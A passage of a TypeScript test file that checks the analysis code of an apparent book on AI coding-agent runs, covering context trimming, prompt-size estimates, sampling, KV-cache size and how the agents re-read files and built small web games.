import { describe, expect, it } from 'vitest'
import { readdirSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { clip } from '@shared/clip'
import { maxReadChars, NOTES_AT_LEAST } from '@shared/loop-limits'
import { PromptSize } from '@shared/prompt-size'
import type { PermissionMode, SessionSnapshot } from '@shared/types'
import { SLOW, type SlowRule } from '@shared/writing-speed'
import { notesRequest, startNow } from '../src/main/agent/reminders'
import { parseArguments } from '../src/main/providers/text-tool-calls'
import { TOOLS as REAL_TOOLS } from '../src/main/tools'
import { endOfRead, linesThatFit } from '../src/main/tools/files'
import { openPageTool } from '../src/main/tools/page'
import { invalidInput } from '../src/main/tools/types'
import {
  CUT_OFF,
  FIRST_PROMPT,
  GLM,
  HAIKU,
  HAIKU_5,
  HAIKU_8,
  MUSE_8,
  MUSE_9_LANES,
  MUSE_LANES,
  NOTES,
  ORNITH,
  ORNITH_2,
  ORNITH_3,
  ORNITH_4,
  ORNITH_5,
  ORNITH_5_CLAUDE_CODE,
  ORNITH_AGAIN,
  PIECES,
  PROTOCOL,
  QWEN_5,
  SONNET,
  THINKING,
  TOOLS,
  WIRE
} from '../src/renderer/src/book/data'
import type { NextStepTaken, RunLane } from '../src/renderer/src/book/data'
import { ABSENCES, ASKED, inWords, outcome, spanOf } from '../src/renderer/src/book/logic/away'
import { FLUSH_MS, messagesOf, writingSpeed } from '../src/renderer/src/book/logic/batches'
import { CALLS, checkCall, trialOf, type Trial } from '../src/renderer/src/book/logic/calls'
import { byHand, STANDS, TESTED, testLines } from '../src/renderer/src/book/logic/carry'
import { ENTRIES, grouped, pointsFor } from '../src/renderer/src/book/logic/compare'
import { clipThen, CUT_TO, CUTS, noteSays } from '../src/renderer/src/book/logic/cuts'
import { judge, QUESTIONS } from '../src/renderer/src/book/logic/gate'
import { findHedges } from '../src/renderer/src/book/logic/hedges'
import { didNext, filesBetween, filesRead, GROUPS, inPrompt, planIn, readNext, stays, wroteAt, type Stay } from '../src/renderer/src/book/logic/keep'
import { kvBytes, kvBytesPerToken, ORNITH_KV } from '../src/renderer/src/book/logic/kv'
import { isRight, qwenConverter, rightFor, type Name } from '../src/renderer/src/book/logic/converter'
import { CHECKS, look, qwenGame, type GamePage } from '../src/renderer/src/book/logic/feedback'
import { spanAt, spans, timeOf } from '../src/renderer/src/book/logic/harnesses'
import { at, jsonLines, shows } from '../src/renderer/src/book/logic/json-lines'
import { HAIKU_PAGE, MUSE_PAGE, pricesWith, waitsWith } from '../src/renderer/src/book/logic/long-result'
import { ollamaKeeps, secondPrompt, type Part } from '../src/renderer/src/book/logic/overflow'
import { fits, GAMES, josa } from '../src/renderer/src/book/logic/particles'
import { purpose, roundsOf } from '../src/renderer/src/book/logic/protocol'
import { answerRightly, begin, left, otherStage, pass, SET_STAGE, TICK } from '../src/renderer/src/book/logic/round'
import { calibrate, firstChanges, fourthRules, nowRules, runRules, secondChanges, simulateRun } from '../src/renderer/src/book/logic/run'
import { byRule, HINT_TEST, RULE } from '../src/renderer/src/book/logic/rule'
import { draw, shape } from '../src/renderer/src/book/logic/sampling'
import { RUNS as RUNS_SCORED } from '../src/renderer/src/book/logic/scores'
import { judgeAnswers, middleOne, readSlowly } from '../src/renderer/src/book/logic/speed'
import { dailyOf, joinRuns, keepNewer } from '../src/renderer/src/book/logic/streak'
import { read, RUNS } from '../src/renderer/src/book/logic/test-runs'
import { cutIntoStretches, handCounts, spellingLines, thinkingTokens, wordProblem } from '../src/renderer/src/book/logic/thinking'
import { replay } from '../src/renderer/src/book/logic/trim'
import { doneBy, exchanges, whoseTime } from '../src/renderer/src/book/logic/turn'
import { filled } from '../src/renderer/src/book/logic/window'
import { FORMATS, PARTS, PLACES } from '../src/renderer/src/book/logic/wire'

describe('a computer that slows down', () => {
  const under = (rule: Partial<SlowRule> = {}) => judgeAnswers(MUSE_LANES.map((lane) => lane.requests), { ...SLOW, ...rule })
  const warned = (rule?: Partial<SlowRule>) => under(rule).flatMap((a) => (a.warn ? [`${a.lane ? 'Claude Code' : 'loop'} #${a.n}${readSlowly(a) ? '' : ', false'}`] : []))

  it('is noticed twice in the run, and never when it read its prompts as fast as ever', () => {
    expect(warned()).toEqual(['Claude Code #12', 'Claude Code #15'])
    expect(under().filter(readSlowly).map((a) => a.n)).toEqual([11, 12, 14, 15])
    expect(under().filter((a) => a.slow).map((a) => a.n)).toEqual([11, 12, 14, 15])
  })

  it('needs a rule with some room: a stricter one takes a long thought for a slow computer', () => {
    expect(warned({ share: 0.5, inARow: 1 })).toEqual(['Claude Code #11', 'Claude Code #14'])
    expect(warned({ share: 0.8 }).filter((w) => w.endsWith('false'))).toHaveLength(3)
    expect(warned({ share: 0.2 })).toEqual([])
  })

  it('and one that knows a long answer from a short one: the first rule raised a false alarm in the ninth run', () => {
    const under = (rule: Partial<SlowRule> = {}) => judgeAnswers(MUSE_9_LANES.map((lane) => lane.requests), { ...SLOW, ...rule })
    expect(under().filter((a) => a.slow)).toEqual([])
    const [alarm, ...more] = under({ usual: middleOne }).filter((a) => a.warn)
    expect(more).toEqual([])
    expect(alarm).toMatchObject({ lane: 0, n: 5, tokens: 2362 })
    expect([alarm!.speed, alarm!.usual].map((x) => Math.round(x!))).toEqual([14, 48])
    // What it read was read as fast as ever.
    expect(under().some(readSlowly)).toBe(false)
    expect(under().flatMap(({ read }) => (read ? [Math.round(read)] : [])).sort((a, b) => a - b).at(0)).toBe(89)
    // In the sixth run, both say the same.
    expect(judgeAnswers(MUSE_LANES.map((lane) => lane.requests), { ...SLOW, usual: middleOne }).flatMap((a) => (a.warn ? [a.n] : []))).toEqual([12, 15])
  })
})

describe('sampling', () => {
  const candidates = [
    { token: 'a', logprob: Math.log(0.5) },
    { token: 'b', logprob: Math.log(0.3) },
    { token: 'c', logprob: Math.log(0.15) },
    { token: 'd', logprob: Math.log(0.05) }
  ]
  it('keeps the shares at temperature 1 with no cuts', () => {
    const s = shape(candidates, { temperature: 1, topK: 4, topP: 1 })
    expect(s.map((x) => x.chance.toFixed(3))).toEqual(['0.500', '0.300', '0.150', '0.050'])
  })
  it('cuts by rank, then by mass, then shares the rest', () => {
    const s = shape(candidates, { temperature: 1, topK: 3, topP: 0.8 })
    expect(s.map((x) => x.cut)).toEqual([null, null, 'top_p', 'top_k'])
    expect(s[0]!.chance).toBeCloseTo(0.5 / 0.8)
  })
  it('sharpens below 1 and picks the top at 0', () => {
    const cold = shape(candidates, { temperature: 0.5, topK: 4, topP: 1 })
    expect(cold[0]!.chance).toBeGreaterThan(0.5)
    expect(shape(candidates, { temperature: 0, topK: 4, topP: 1 }).map((x) => x.chance)).toEqual([1, 0, 0, 0])
  })
  it('draws in proportion', () => {
    const s = shape(candidates, { temperature: 1, topK: 4, topP: 1 })
    expect(draw(s, () => 0.49)).toBe(0)
    expect(draw(s, () => 0.51)).toBe(1)
    expect(draw(s, () => 0.999)).toBe(3)
  })
})

describe('KV cache', () => {
  it('is 32 KiB a token for ornith, 1 GiB at 32K', () => {
    expect(kvBytesPerToken(ORNITH_KV)).toBe(32 * 1024)
    expect(kvBytes(ORNITH_KV, 32768)).toBe(2 ** 30)
  })
})

describe('hedges', () => {
  it('finds whole words, longest first', () => {
    const text = 'This should be fine, presumably. Shouldering it is likely OK.'
    expect(findHedges(text).map((s) => text.slice(s.start, s.end))).toEqual(['should be', 'presumably', 'likely'])
  })
})

describe('streaks', () => {
  it('joins a guest run to a login run where keeping the newer loses it', () => {
    const login = dailyOf([1, 2, 3, 4, 5, 6])
    const guest = dailyOf([7])
    expect(keepNewer(login, guest)).toEqual({ day: 7, run: 1 })
    expect(joinRuns(login, guest)).toEqual({ day: 7, run: 7 })
    expect(joinRuns(guest, login)).toEqual({ day: 7, run: 7 })
  })
  it('does not join runs with a day between them', () => {
    expect(joinRuns(dailyOf([1, 2]), dailyOf([4]))).toEqual({ day: 4, run: 1 })
  })
})

describe("Qwen's converter", () => {
  /** The page it runs in: two fields, each with what the other one shows after every key. */
  const open = () => {
    const field = () => Object.assign(new EventTarget(), { value: '' })
    const fields: Record<Name, EventTarget & { value: string }> = { celsius: field(), fahrenheit: field() }
    qwenConverter({ getElementById: (id) => fields[id as Name] })
    return (name: Name, texts: string[]) =>
      texts.map((text) => {
        fields[name].value = text
        fields[name].dispatchEvent(new Event('input'))
        return fields[name === 'celsius' ? 'fahrenheit' : 'celsius'].value
      })
  }
  it('works for a script that sets a value in one go, as its own did', () => {
    const page = open()
    expect(page('celsius', ['100'])).toEqual(['212'])
    expect(page('fahrenheit', ['32'])).toEqual(['0'])
  })
  it('takes the first key of a person, and no other', () => {
    const shown = open()('celsius', ['1', '10', '100'])
    expect(shown).toEqual(['33.8', '33.8', '33.8'])
    expect(['1', '10', '100'].map((text, i) => isRight(shown[i]!, rightFor('celsius', text)))).toEqual([true, false, false])
  })
  it('is measured against the right answers', () => {
    expect([rightFor('celsius', '37.5'), rightFor('fahrenheit', '100'), rightFor('celsius', '')]).toEqual(['99.5', '37.78', ''])
    expect([isRight('0', '0'), isRight('', ''), isRight('0', ''), isRight('', '0'), isRight('33.33', '33.34')]).toEqual([true, true, false, false, true])
  })
})

describe('the trim replay', () => {
  const c = calibrate(ORNITH)
  const recorded = ORNITH.requests.filter((r) => r.trimmedBefore).map((r) => [r.n, r.trimmedBefore])

  it('makes the trims the run made, under the rules it ran with', () => {
    const replayed = simulateRun(c, runRules(ORNITH.window)).steps.filter((s) => s.trimmed)
    expect(recorded).toHaveLength(10)
    expect(replayed.map((s) => [s.n, s.trimmed])).toEqual(recorded)
  })

  it('fits the prompts the server counted', () => {
    expect(c.fit.meanError).toBeLessThan(0.03)
    expect(c.restore).toBe(2153)
  })

  it('finds what the chapter says the rules change', () => {
    const W = ORNITH.window
    const at = (rules: ReturnType<typeof runRules>) => {
      const { trims, seconds } = simulateRun(c, rules)
      return `${trims} trims, ${(seconds / 60).toFixed(1)} min`
    }
    expect(at(runRules(W))).toBe('10 trims, 13.2 min')
    expect(at(firstChanges(W))).toBe('8 trims, 10.5 min')
    expect(at(secondChanges(W))).toBe('7 trims, 9.7 min')
    expect(at(nowRules(W))).toBe('5 trims, 8.3 min')
  })

  it('leaves room for the longest answer', () => {
    const largest = (rules: ReturnType<typeof runRules>) => Math.max(...simulateRun(c, rules).steps.map((s) => s.prompt)) / ORNITH.window
    expect(Math.round(largest(runRules(ORNITH.window)) * 100)).toBe(76)
    expect(Math.round(largest(secondChanges(ORNITH.window)) * 100)).toBe(68)
    expect(Math.round(largest(nowRules(ORNITH.window)) * 100)).toBe(77)
    // Counting only what is sent, but still at 3.5 characters a token, comes closest to the window.
    expect(Math.round(largest({ ...firstChanges(ORNITH.window), estimate: 'sent' }) * 100)).toBe(82)
    expect(Math.max(...ORNITH.requests.map((r) => r.output ?? 0))).toBe(955)
  })
})

describe('the loop’s estimates, against what Ollama counted', () => {
  /** How far each way of estimating was off at the requests with a count, and one before, to compare: mean, then worst. */
  function errors(lane: RunLane) {
    const c = calibrate(lane)
    const size = new PromptSize()
    const off: Record<'all' | 'sent' | 'count', number[]> = { all: [], sent: [], count: [] }
    for (const step of replay(c.fixed, lane.task, c.exchanges, runRules(lane.window))) {
      const counted = lane.requests[step.n - 1]!.prompt
      const chars = c.fixed * 3.5 + step.sent
      if (!counted) continue
      if (lane.requests[step.n - 2]?.prompt) {
        off.all.push(step.estimate / counted - 1)
        off.sent.push(chars / 3.5 / counted - 1)
        off.count.push(size.tokens(chars) / counted - 1)
      }
      size.counted(chars, counted)
    }
    const pct = (x: number) => Math.round(x * 1000) / 10
    const summary = (all: number[]) => ({
      n: all.length,
      mean: pct(all.reduce((sum, x) => sum + Math.abs(x), 0) / all.length),
      low: pct(Math.min(...all)),
      high: pct(Math.max(...all)),
      last: pct(all.at(-1)!)
    })
    return { all: summary(off.all), sent: summary(off.sent), count: summary(off.count) }
  }

  it('were far off in both runs, and are not from the last count', () => {
    expect(errors(ORNITH)).toEqual({
      all: { n: 27, mean: 13.6, low: -15.3, high: 37.5, last: 20.8 },
      sent: { n: 27, mean: 22.2, low: -25.4, high: -18.2, last: -19.3 },
      count: { n: 27, mean: 1.6, low: -7.4, high: 6.3, last: -0.2 }
    })
    expect(errors(ORNITH_2)).toEqual({
      all: { n: 26, mean: 49, low: 13.6, high: 109.2, last: 33 },
      sent: { n: 26, mean: 24.1, low: -27, high: -21.4, last: -24.5 },
      count: { n: 26, mean: 2, low: -6.1, high: 5.4, last: 3.1 }
    })
  })
})

describe('the second run', () => {
  const c = calibrate(ORNITH_2)
  const recorded = ORNITH_2.requests.filter((r) => r.trimmedBefore).map((r) => [r.n, r.trimmedBefore])

  it('replays all sixteen trims, at the requests and of the sizes the run made', () => {
    expect(recorded).toHaveLength(16)
    const replayed = simulateRun(c, runRules(ORNITH_2.window)).steps.filter((s) => s.trimmed)
    expect(replayed.map((s) => [s.n, s.trimmed])).toEqual(recorded)
    expect(recorded.reduce((sum, [, n]) => sum + n!, 0)).toBe(62)
  })

  it('fits its prompts, and finds the point a trim first went back to', () => {
    expect(c.fit.meanError).toBeLessThan(0.03)
    expect(c.restore).toBe(2429)
  })

  it('finds what the scorecard and the chapter say of it', () => {
    const run = simulateRun(c, runRules(ORNITH_2.window))
    const second = run.steps[1]!.prompt
    expect(second).toBeGreaterThan(ORNITH_2.window * 1.4)
    expect(Math.round(second / 100) * 100).toBe(46800)
    const rules = [runRules, firstChanges, secondChanges, nowRules].map((r) => simulateRun(c, r(ORNITH_2.window)))
    expect(rules.map((r) => r.trims)).toEqual([16, 14, 8, 6])
    expect(rules.map((r) => (r.seconds / 60).toFixed(1))).toEqual(['17.4', '13.7', '9.5', '8.6'])
    expect(rules.map((r) => Math.round((Math.max(...r.steps.map((s) => s.prompt)) / ORNITH_2.window) * 100))).toEqual([146, 95, 69, 79])
  })
})

describe('the fourth run', () => {
  const rules = fourthRules(ORNITH_4.window)
  const c = calibrate(ORNITH_4, rules)
  const all = stays(ORNITH_4)
  const readsOf = (results: readonly Stay[]) => results.filter((s) => s.tool === 'Read' && !s.error)
  const reads = readsOf(all)
  const mean = (numbers: number[]) => numbers.reduce((sum, n) => sum + n, 0) / numbers.length
  /** How often it went back to a file, and how often that file's text was gone by then. */
  const wentBack = (results: readonly Stay[]) => {
    const back = readsOf(results).filter((s) => readsOf(results).some((r) => r.label === s.label && r.asked < s.asked))
    return [back.length, back.filter((s) => !readsOf(inPrompt(results, s.asked)).some((r) => r.label === s.label)).length]
  }
  /** For how many requests a result that a trim took had been in the prompt. */
  const stayed = (results: readonly Stay[]) => mean(results.filter((s) => s.gone).map((s) => s.gone! - s.asked - 1))
  const chars = (requests: typeof HAIKU.requests) => requests.reduce((sum, r) => sum + r.tools.reduce((s, t) => s + t.chars, 0), 0)

  it('replays its fifteen trims exactly, under the rules CTB Code had then', () => {
    const recorded = ORNITH_4.requests.filter((r) => r.trimmedBefore).map((r) => [r.n, r.trimmedBefore])
    expect(recorded).toHaveLength(15)
    expect(c.recorded.filter((s) => s.trimmed).map((s) => [s.n, s.trimmed])).toEqual(recorded)
  })

  it('finds what the chapter says other rules would have changed', () => {
    const at = (more: Partial<typeof rules>) => {
      const { trims, steps } = simulateRun(c, { ...rules, ...more })
      return [trims, Math.round(mean(steps.filter((s) => s.trimmed).map((s) => s.prompt)) / 100) * 100]
    }
    expect(at({})).toEqual([15, 28400])
    expect(at({ spare: 1 })).toEqual([11, 19000])
    expect(at({ readCap: rules.readCap / 2 })).toEqual([7, 20700])
    expect(at({ spare: 1, readCap: rules.readCap / 2 })).toEqual([7, 17500])
    expect(at(nowRules(ORNITH_4.window))).toEqual([8, 17400])
  })

  it('had in each prompt the results that a replay of its trims leaves there', () => {
    const recording = JSON.parse(readFileSync(join(__dirname, '../docs/sessions/2026-12-25-addition-speed-game.json'), 'utf8'))
    const lane = recording.session.lanes.find((l: { profile: { engine: string } }) => l.profile.engine === 'builtin')
    const sent = lane.trace.filter((e: { kind: string; data?: { body?: { messages?: unknown } } }) => e.kind === 'request' && e.data?.body?.messages)
    expect(sent).toHaveLength(40)
    for (const { step, data } of sent) {
      const results = data.body.messages.filter((m: { role: string }) => m.role === 'tool')
      const whole = results.flatMap((m: { content: string }, i: number) => (m.content.startsWith('[Earlier output of') ? [] : [i]))
      expect(whole, `request ${step}`).toEqual(inPrompt(all, step).map((s) => all.indexOf(s)))
    }
  })

  it('read the same files again, most often because they were gone', () => {
    expect([all.length, all.filter((s) => s.gone).length]).toEqual([80, 75])
    expect(filesRead(all).slice(0, 2).map((f) => [f.file, f.stays.length])).toEqual([['index.html', 10], ['js/game.js', 10]])
    expect([filesRead(all).length, reads.length]).toEqual([20, 71])
    expect(wentBack(all)).toEqual([51, 39])
    expect(stayed(all)).toBeCloseTo(2.9, 1)
    expect(Math.floor(reads.reduce((sum, s) => sum + s.chars, 0) / c.fit.perToken / ORNITH_4.window)).toBe(5)
  })

  it('left little room between its trims', () => {
    const after = ORNITH_4.requests.filter((r) => r.trimmedBefore).map((r) => r.prompt!)
    expect(Math.round(mean(after) / 1000)).toBe(28)
    expect(Math.round((mean(after) / ORNITH_4.window) * 100)).toBe(42)
    const spared = ORNITH_4.requests.filter((r) => r.trimmedBefore).map((r) => {
      const two = ORNITH_4.requests.slice(r.n - 3, r.n - 1)
      return (chars(two) + two.reduce((sum, x) => sum + x.said.text + x.said.calls, 0)) / c.fit.perToken
    })
    expect(Math.round(mean(spared) / 1000)).toBe(21)
    expect(Math.round(chars(ORNITH_4.requests) / c.fit.perToken / 40 / 1000)).toBe(9)
    expect(Math.max(...ORNITH_4.requests.map((r) => r.prompt!)) / ORNITH_4.window).toBeCloseTo(0.67, 2)
  })

  it('was estimated well, as the chapter on the window says', () => {
    const off = c.recorded.slice(1).map((s) => s.estimate / ORNITH_4.requests[s.n - 1]!.prompt! - 1)
    expect((mean(off.map(Math.abs)) * 100).toFixed(1)).toBe('3.6')
    expect(Math.round(Math.min(...off) * 100)).toBe(-16)
  })

  it('made its plan three times over', () => {
    expect(ORNITH_4.requests.filter((r) => planIn(r.reasoning)).map((r) => r.n)).toEqual([10, 22, 25])
    expect(planIn('Let me think.\n1. Read a file\n2. Look at it\n3. Create a page')).toBeNull()
  })

  it('got further once more, after the fixes', () => {
    const again = stays(ORNITH_AGAIN)
    const { requests } = ORNITH_AGAIN
    const trims = requests.filter((r) => r.trimmedBefore)
    expect([requests.length, trims.length]).toEqual([40, 4])
    expect(mean(trims.map((r) => r.prompt!))).toBeCloseTo(16201, 0)
    expect(mean(ORNITH_4.requests.filter((r) => r.trimmedBefore).map((r) => r.prompt!))).toBeCloseTo(27717, 0)
    expect([filesRead(again).length, readsOf(again).length, ...wentBack(again)]).toEqual([14, 30, 16, 8])
    expect(stayed(again)).toBeCloseTo(5.7, 1)
    // Asked right before each trim; the same answer wrote a file twice.
    const learned = requests.filter((r) => r.learned)
    expect(learned.map((r) => r.n)).toEqual(trims.map((r) => r.n - 1))
    expect(learned.map((r) => r.learned!.length)).toEqual([552, 764, 846, 490])
    expect(wroteAt(again)).toEqual([14, 15, 17, 30, 32, 35, 36, 39])
    expect(learned.filter((r) => wroteAt(again).includes(r.n)).map((r) => r.n)).toEqual([14, 35])
    expect(wroteAt(all)).toEqual([])
  })

  it('needed far less, as its other model showed', () => {
    const first = HAIKU.requests.findIndex((r) => r.tools.some((t) => t.name === 'Write'))
    expect(first + 1).toBe(4)
    expect(chars(HAIKU.requests.slice(0, first))).toBe(44016)
    expect(Math.round(44016 / c.fit.perToken / 1000)).toBe(19)
    expect(reads.reduce((sum, s) => sum + s.chars, 0) / 44016).toBeCloseTo(18.8, 1)
  })
})

describe('the fifth run', () => {
  const session = JSON.parse(readFileSync(join(__dirname, '../docs/sessions/2026-12-28-addition-speed-game.json'), 'utf8')).session
  const minutes = (ms: number) => (ms / 60_000).toFixed(1)
  const mean = (numbers: number[]) => numbers.reduce((sum, n) => sum + n, 0) / numbers.length

  describe('ornith in two harnesses', () => {
    const loop = spans(ORNITH_5)
    const claudeCode = spans(ORNITH_5_CLAUDE_CODE)
    const summaries = ORNITH_5_CLAUDE_CODE.requests.flatMap((r) => (r.summary ? [{ follows: r.n - 1, next: r.prompt!, ...r.summary }] : []))
    const reads = filesRead(stays(ORNITH_5_CLAUDE_CODE))

    it('took as long for its requests, and far longer to sum up', () => {
      expect([loop.length, claudeCode.length, summaries.length]).toEqual([40, 73, 13])
      expect([minutes(timeOf(loop, 'look', 'write', 'words')), minutes(timeOf(claudeCode, 'look', 'write', 'words')), minutes(timeOf(claudeCode, 'sum'))]).toEqual(['38.7', '38.1', '103.7'])
      // Together they are the turn, but for a moment.
      expect(timeOf(claudeCode, 'look', 'write', 'sum', 'words') / ORNITH_5_CLAUDE_CODE.turn.ms).toBeCloseTo(1, 2)
      expect([spanAt(claudeCode, 0), claudeCode[spanAt(claudeCode, claudeCode[8]!.from)]!.did, spanAt(claudeCode, 1e9)]).toEqual([0, 'sum', 72])
    })

    it('wrote from the fifth request on in one, and never in the other', () => {
      expect(wroteAt(stays(ORNITH_5)).slice(0, 3)).toEqual([5, 6, 8])
      expect(wroteAt(stays(ORNITH_5))).toHaveLength(13)
      expect(ORNITH_5.requests.filter((r) => r.learned).map((r) => r.n)).toEqual([5, 23])
      expect(ORNITH_5.requests.filter((r) => r.trimmedBefore).map((r) => r.n)).toEqual([6, 24])
      expect(wroteAt(stays(ORNITH_5_CLAUDE_CODE))).toEqual([])
    })

    it('had room for four requests between two summaries', () => {
      expect(summaries.map((s) => s.follows)).toEqual([8, 12, 16, 19, 24, 27, 30, 33, 37, 39, 43, 48, 52])
      expect(summaries.map((s) => s.kept)).toEqual([1, 1, 1, 1, 1, 1, 1, 1, 1, 0, 1, 1, 1])
      expect(Math.round(mean(summaries.map((s) => s.next)) / 1000)).toBe(20)
      expect([minutes(Math.min(...summaries.map((s) => s.ms))), minutes(Math.max(...summaries.map((s) => s.ms)))]).toEqual(['3.2', '19.5'])
    })

    it('read what its summaries had lost, and not what they told it to read', () => {
      const asked = ORNITH_5_CLAUDE_CODE.requests.flatMap((r) => r.tools.filter((t) => t.name === 'Read'))
      expect([asked.length, asked.filter((t) => t.label === 'js/speed.js').length]).toEqual([50, 26])
      expect(reads.map((f) => [f.file, f.stays.length]).slice(0, 4)).toEqual([['js/speed.js', 21], ['js/speed-game.js', 10], ['js/sumdiff.js', 5], ['js/sumdiff-game.js', 4]])
      const note = 'I should finish reading `css/speed.css`, `js/speed.test.js`, the `index.html` speed entry, and `js/sumdiff-game.js`'
      const same = summaries.filter((s) => s.says?.startsWith(note))
      expect([same.map((s) => summaries.indexOf(s) + 1), new Set(same.map((s) => s.says)).size]).toEqual([[5, 6, 7, 8, 9], 1])
      const after = ORNITH_5_CLAUDE_CODE.requests.filter((r) => r.n > same[0]!.follows).flatMap((r) => r.tools.map((t) => t.label))
      for (const file of ['css/speed.css', 'js/speed.test.js', 'index.html', 'js/sumdiff-game.js']) expect(after.some((label) => label.includes(file)), file).toBe(false)
    })
  })

  describe("Qwen's game", () => {
    const lane = session.lanes.find((l: { profile: { model: string; engine: string } }) => l.profile.model.startsWith('Qwen') && l.profile.engine === 'builtin')
    /** The page it runs on, as plain objects, and a round on it. */
    const open = (keep?: boolean) => {
      const page: GamePage = {
        prompt: { textContent: '' },
        input: { value: '', focus: () => {} },
        result: { textContent: '', className: '', hidden: false },
        score: { textContent: '' },
        streak: { textContent: '' }
      }
      const game = qwenGame(page, { keep })
      return (off: number) => {
        const scoreBefore = Number(page.score.textContent)
        page.input.value = String(game.question().ans + off)
        game.answer()
        return { ...look(page, { right: off === 0, scoreBefore }), text: page.result.textContent }
      }
    }

    it('says whether an answer was right, and hides it at once', () => {
      const answer = open()
      expect(answer(0)).toEqual({ seen: false, says: true, score: true, text: '✓ 정답!' })
      expect(answer(1)).toMatchObject({ seen: false, says: true, score: true })
    })

    it('shows it without the call that hides it', () => {
      const answer = open(true)
      expect(answer(0)).toMatchObject({ seen: true, says: true, score: true })
      expect(answer(1).text).toMatch(/^✗ 오답! 정답: \d+$/)
    })

    it('was caught by four of its checks, and not by the last', () => {
      let step = 0
      const scripts: Array<{ step: number; script: string; result: string }> = []
      let game = ''
      for (const item of lane.items) {
        if (item.kind === 'step') step = item.step
        if (item.kind !== 'tool') continue
        if (item.name === 'OpenPage' && item.input.script) scripts.push({ step, script: item.input.script, result: item.result })
        if (item.name === 'Write' && item.input.file_path.endsWith('addspeed-game.js')) game = item.input.content
      }
      expect(game).toMatch(/function nextProblem\(\) \{[^}]*hideResult\(\);\s*\}/)
      const about = scripts.filter((s) => s.script.includes('result.hidden'))
      expect(CHECKS.first.title).toBe(`Requests ${about.map((s) => s.step).join(', ').replace(/, (\d+)$/, ' and $1')}`)
      for (const { result } of about) expect(result).toMatch(/result (should be visible after answer|hidden after submit|still hidden)/)
      const last = scripts.find((s) => s.result.includes('ALL CHECKS PASSED'))!
      expect([CHECKS.last.title, last.script.includes('hidden) errors.push(\'result')]).toEqual([`Request ${last.step}`, false])
      for (const { script } of [...about.slice(0, 3), last]) expect(script).toMatch(/정답[\s\S]*score/)
    })
  })
})

describe('the next step after a trim, asked for again', () => {
  const ways = GROUPS.flatMap((g) => g.ways)
  /** The first eight ways, with notes, a plan or a reminder. The others tell it firmly, or ask for a step. */
  const cures = ways.slice(0, 8)
  const all = cures.flatMap((w) => w.tries(NOTES))

  it('has four tries of each way, each with the notes it was given', () => {
    expect(ways.map((w) => w.tries(NOTES).length)).toEqual(Array(16).fill(4))
    for (const [i, one] of NOTES.asked.entries()) {
      expect(one.notes.length, `notes ${i + 1}`).toBeGreaterThan(200)
      expect(ways.filter((w) => w.notes?.(NOTES, i) === one.notes)).toHaveLength(2)
    }
    // What it went on to from them, with nothing cut yet.
    expect(NOTES.asked.filter((one) => one.then?.name === 'Write').map((one) => one.then!.on)).toEqual(['js/addition.js', 'js/sumadd.js'])
  })

  it('was sent as the run sent it, and longer by half with that trim undone', () => {
    const sent = ORNITH_4.requests[NOTES.request - 1]!
    expect(sent.trimmedBefore).toBeGreaterThan(0)
    for (const step of NOTES.asSent) expect(step.prompt).toBe(sent.prompt)
    for (const step of NOTES.untrimmed) expect(step.prompt! / sent.prompt!).toBeGreaterThan(1.5)
    // What earlier trims had taken stayed gone in every try.
    const gone = stays(ORNITH_4).filter((s) => s.gone !== null && s.gone < NOTES.request)
    expect(gone).toHaveLength(44)
    expect(ORNITH_4.requests.filter((r) => r.trimmedBefore && r.n < NOTES.request)).toHaveLength(9)
  })

  it('tells a step that begins to write from one that reads', () => {
    const step = (name: string, on = ''): NextStepTaken => ({ ...NOTES.asSent[0]!, calls: [{ name, on, chars: 10 }] })
    expect(['Write', 'Edit', 'Read', 'Grep', 'TodoWrite', ''].map((name) => didNext(step(name)))).toEqual(['write', 'write', 'read', 'read', 'notes', 'other'])
    expect([didNext(step('Write', 'NOTES.md')), didNext(step('Write', 'js/notes-game.js'))]).toEqual(['notes', 'write'])
    expect([didNext(step('Bash', "cat > js/a.js <<'EOF'")), didNext(step('Bash', 'ls js/'))]).toEqual(['write', 'read'])
    expect(readNext(NOTES.asSent[0]!)).toBe(2)
  })

  it('was asked for notes and the first step in the words that the loop has now', () => {
    for (const at of ['before', 'first'] as const) expect(NOTES.atOnce[at].text).toBe(`[CTB Code: ${notesRequest('nothing', false, false)}]`)
    expect(NOTES.atOnce.after.text).toBe(`[CTB Code: ${startNow(NOTES.request - 1)}]`)
  })

  it('began in some tries when asked to say what it knows, and put “notes” into files', () => {
    /** Of these tries: those that said what they know in the answer, that put it into a file or a list, and that began the game. */
    const outcome = ({ tries }: { tries: NextStepTaken[] }) => [
      tries.filter((s) => s.said.length >= NOTES_AT_LEAST).length,
      tries.filter((s) => didNext(s) === 'notes').length,
      tries.filter((s) => didNext(s) === 'write').length
    ]
    const { atOnce, words } = NOTES
    expect({
      say: [atOnce.first, atOnce.before, atOnce.after].map(outcome),
      notes: [words.notes.first, words.notes.before].map(outcome),
      here: [words.here.first, words.here.before].map(outcome),
      firmly: outcome(atOnce.firmly)
    }).toEqual({
      say: [[4, 0, 1], [4, 0, 3], [3, 0, 1]],
      notes: [[0, 4, 0], [2, 2, 1]],
      here: [[0, 4, 0], [4, 0, 1]],
      firmly: [0, 0, 0]
    })
  })

  it('went back to reading each time, less often with its notes, and to files it still had', () => {
    expect(all.map(didNext)).toEqual(Array(32).fill('read'))
    expect(cures.map((w) => w.tries(NOTES).reduce((sum, s) => sum + readNext(s), 0))).toEqual([10, 8, 9, 5, 8, 6, 9, 6])
    const run = stays(ORNITH_4)
    const sent = inPrompt(run, NOTES.request)
    const undone = [...sent, ...run.filter((s) => s.gone === NOTES.request)]
    expect([sent.length, undone.length]).toEqual([4, 9])
    // A path and nothing else: from the first line. One had the lane's folder in front.
    const again = (tries: NextStepTaken[], there: Stay[]) =>
      tries.filter((s) => s.calls.some((c) => c.name === 'Read' && there.some((t) => t.label === c.on) && [16, 86].includes(c.chars - c.on.length)))
    const whole = [...NOTES.untrimmed, ...NOTES.told.untrimmed]
    expect(again(whole, undone).length + again(all.filter((s) => !whole.includes(s)), sent).length).toBe(10)
  })
})

describe('a function that the reads cut in two', () => {
  it('came out wrong each time, and with one mistake left once it was read whole', async () => {
    // @ts-expect-error: a plain script, with no types of its own
    const { bodyIn, ENDS, judge, ownLines, readWhole, turnAt } = await import('../scripts/book-pieces.mjs')
    const recording = JSON.parse(readFileSync(join(__dirname, '../docs/sessions/2026-12-27-addition-speed-game.json'), 'utf8'))
    const { body, answer, files, logic } = turnAt(recording)
    const game: string = answer.call.content
    const prompts = { pieces: body.messages, whole: readWhole(body.messages, files) }
    const run = { text: bodyIn(game), way: 'pieces' as const, kept: PIECES.run }
